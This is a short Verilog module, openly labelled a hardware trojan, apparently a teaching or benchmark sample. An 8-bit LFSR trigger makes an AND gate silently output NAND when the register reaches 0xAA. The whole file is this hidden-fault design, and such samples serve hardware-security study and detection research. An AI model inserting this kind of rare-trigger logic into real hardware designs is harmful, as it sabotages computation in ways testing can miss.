module lfsr_trojan (
    input wire clk,
    input wire reset,
    input wire A,
    input wire B,
    output reg Y
);

reg [7:0] lfsr;

/* LFSR Trigger */

always @(posedge clk or posedge reset)
begin

    if (reset)
        lfsr <= 8'h1;

    else
        lfsr <= {
            lfsr[6:0],
            lfsr[7] ^ lfsr[5]
        };

end

/* Trojan Payload */

always @(*)
begin

    if (lfsr == 8'hAA)
        Y = ~(A & B);

    else
        Y = A & B;

end

endmodule